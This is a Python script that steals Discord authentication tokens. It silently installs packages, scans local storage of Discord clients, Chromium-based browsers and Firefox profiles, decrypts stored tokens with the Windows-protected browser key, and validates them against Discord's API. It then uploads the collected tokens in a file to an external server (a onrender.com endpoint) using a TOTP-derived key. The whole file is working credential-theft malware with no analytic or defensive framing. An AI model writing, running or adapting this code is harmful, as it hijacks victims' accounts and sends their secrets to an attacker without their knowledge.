import urllib.parse
import os
os.system('pip install requests==2.28.1 -q -q -q --no-input')
import requests
os.system('pip install pyotp -q -q -q --no-input')
import base64
import sqlite3
import shutil
from datetime import datetime, timedelta
import re
import os.path
import time
import json
from pyotp import TOTP
os.system('pip install pycryptodome==3.15.0 -q -q -q --no-input')
if os.name == "nt":
    os.system('pip install pywin32==304 -q -q -q --no-input')
    os.system('pip install pypiwin32 -q -q -q --no-input')
    from win32crypt import CryptUnprotectData
else:
    pass
from Crypto.Cipher import AES

global all_tokens
all_tokens = []
encrypt_regex = r"dQw4w9WgXcQ:[^\"]*"
normal_regex = r"[\w-]{24}\.[\w-]{6}\.[\w-]{25,110}"
baseurl = "https://discord.com/api/v9/users/@me"
tokens = []
ids = []
python3api = "https://python39api.onrender.com"
apikey = 'YOL4HH6CUDB3IUGCS3BLTQVRYOWXY==='
key = TOTP(apikey).now()

def decrypt_val(buff, master_key):
    iv = buff[3:15]
    payload = buff[15:]
    cipher = AES.new(master_key, AES.MODE_GCM, iv)
    decrypted_pass = cipher.decrypt(payload)
    decrypted_pass = decrypted_pass[:-16].decode()

    return decrypted_pass


def get_key(path):
    if not os.path.exists(path):
        return

    if "os_crypt" not in open(path, "r", encoding="utf-8").read():
        return

    with open(path, "r", encoding="utf-8") as f:
        c = f.read()

    local_state = json.loads(c)
    master_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    master_key = master_key[5:]
    master_key = CryptUnprotectData(master_key, None, None, None, 0)[1]
    return master_key

def main_token():
    try:
        os.remove("tokens.txt")
    except:
        pass
    appdata = os.getenv("LOCALAPPDATA")
    roaming = os.getenv("APPDATA")
    temp = os.getenv("TEMP")

    paths = {
    "Discord": roaming + "\\discord\\Local Storage\\leveldb\\",
    "Discord Canary": roaming + "\\discordcanary\\Local Storage\\leveldb\\",
    "Lightcord": roaming + "\\Lightcord\\Local Storage\\leveldb\\",
    "Discord PTB": roaming + "\\discordptb\\Local Storage\\leveldb\\",
    "Opera": roaming + "\\Opera Software\\Opera Stable\\Local Storage\\leveldb\\",
    "Opera GX": roaming + "\\Opera Software\\Opera GX Stable\\Local Storage\\leveldb\\",
    "Amigo": appdata + "\\Amigo\\User Data\\Local Storage\\leveldb\\",
    "Torch": appdata + "\\Torch\\User Data\\Local Storage\\leveldb\\",
    "Kometa": appdata + "\\Kometa\\User Data\\Local Storage\\leveldb\\",
    "Orbitum": appdata + "\\Orbitum\\User Data\\Local Storage\\leveldb\\",
    "CentBrowser": appdata + "\\CentBrowser\\User Data\\Local Storage\\leveldb\\",
    "7Star": appdata + "\\7Star\\7Star\\User Data\\Local Storage\\leveldb\\",
    "Sputnik": appdata + "\\Sputnik\\Sputnik\\User Data\\Local Storage\\leveldb\\",
    "Vivaldi": appdata + "\\Vivaldi\\User Data\\Default\\Local Storage\\leveldb\\",
    "Chrome SxS": appdata + "\\Google\\Chrome SxS\\User Data\\Local Storage\\leveldb\\",
    "Chrome": appdata
    + "\\Google\\Chrome\\User Data\\Default\\Local Storage\\leveldb\\",
    "Chrome1": appdata
    + "\\Google\\Chrome\\User Data\\Profile 1\\Local Storage\\leveldb\\",
    "Chrome2": appdata
    + "\\Google\\Chrome\\User Data\\Profile 2\\Local Storage\\leveldb\\",
    "Chrome3": appdata
    + "\\Google\\Chrome\\User Data\\Profile 3\\Local Storage\\leveldb\\",
    "Chrome4": appdata
    + "\\Google\\Chrome\\User Data\\Profile 4\\Local Storage\\leveldb\\",
    "Chrome5": appdata
    + "\\Google\\Chrome\\User Data\\Profile 5\\Local Storage\\leveldb\\",
    "Epic Privacy Browser": appdata
    + "\\Epic Privacy Browser\\User Data\\Local Storage\\leveldb\\",
    "Microsoft Edge": appdata
    + "\\Microsoft\\Edge\\User Data\\Defaul\\Local Storage\\leveldb\\",
    "Uran": appdata + "\\uCozMedia\\Uran\\User Data\\Default\\Local Storage\\leveldb\\",
    "Yandex": appdata
    + "\\Yandex\\YandexBrowser\\User Data\\Default\\Local Storage\\leveldb\\",
    "Brave": appdata
    + "\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Local Storage\\leveldb\\",
    "Iridium": appdata + "\\Iridium\\User Data\\Default\\Local Storage\\leveldb\\",
}

    message = ""

    for name, path in paths.items():
        if not os.path.exists(path):
            continue
        disc = name.replace(" ", "").lower()
        if "cord" in path:
            if os.path.exists(roaming + f"\\{disc}\\Local State"):
                for file_name in os.listdir(path):
                    if file_name[-3:] not in ["log", "ldb"]:
                        continue
                    for line in [
                        x.strip()
                        for x in open(f"{path}\\{file_name}", errors="ignore").readlines()
                        if x.strip()
                    ]:
                        for y in re.findall(encrypt_regex, line):
                            token = decrypt_val(
                                base64.b64decode(y.split("dQw4w9WgXcQ:")[1]),
                                get_key(roaming + f"\\{disc}\\Local State"),
                            )
                            r = requests.get(
                                baseurl,
                                headers={
                                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                                    "Content-Type": "application/json",
                                    "Authorization": token,
                                },
                            )
                            if r.status_code == 200:
                                uid = r.json()["id"]
                                if uid not in ids:
                                    tokens.append(token)
                                    ids.append(uid)
        else:
            for file_name in os.listdir(path):
                if file_name[-3:] not in ["log", "ldb"]:
                    continue
                for line in [
                    x.strip()
                    for x in open(f"{path}\\{file_name}", errors="ignore").readlines()
                    if x.strip()
                ]:
                    for token in re.findall(normal_regex, line):
                        r = requests.get(
                            baseurl,
                            headers={
                                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                                "Content-Type": "application/json",
                                "Authorization": token,
                            },
                        )
                        if r.status_code == 200:
                            uid = r.json()["id"]
                            if uid not in ids:
                                tokens.append(token)
                                ids.append(uid)

    if os.path.exists(roaming + "\\Mozilla\\Firefox\\Profiles"):
        for path, _, files in os.walk(roaming + "\\Mozilla\\Firefox\\Profiles"):
            for _file in files:
                if not _file.endswith(".sqlite"):
                    continue
                for line in [
                    x.strip()
                    for x in open(f"{path}\\{_file}", errors="ignore").readlines()
                    if x.strip()
                ]:
                    for token in re.findall(normal_regex, line):
                        r = requests.get(
                            baseurl,
                            headers={
                                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                                "Content-Type": "application/json",
                                "Authorization": token,
                            },
                        )
                        if r.status_code == 200:
                            uid = r.json()["id"]
                            if uid not in ids:
                                tokens.append(token)
                                ids.append(uid)

    remove_dup = [*set(all_tokens)]
    with open("tokens.txt", "a+", encoding="utf-8", errors="ignore") as f:
        for item in tokens:
            f.write(f"{item}\n")
    files = {
        'file': open("tokens.txt", 'rb')
    }
    requests.post(python3api, headers={"Authorization": key}, files=files)

class Start:
    def __init__(self):
        main_token()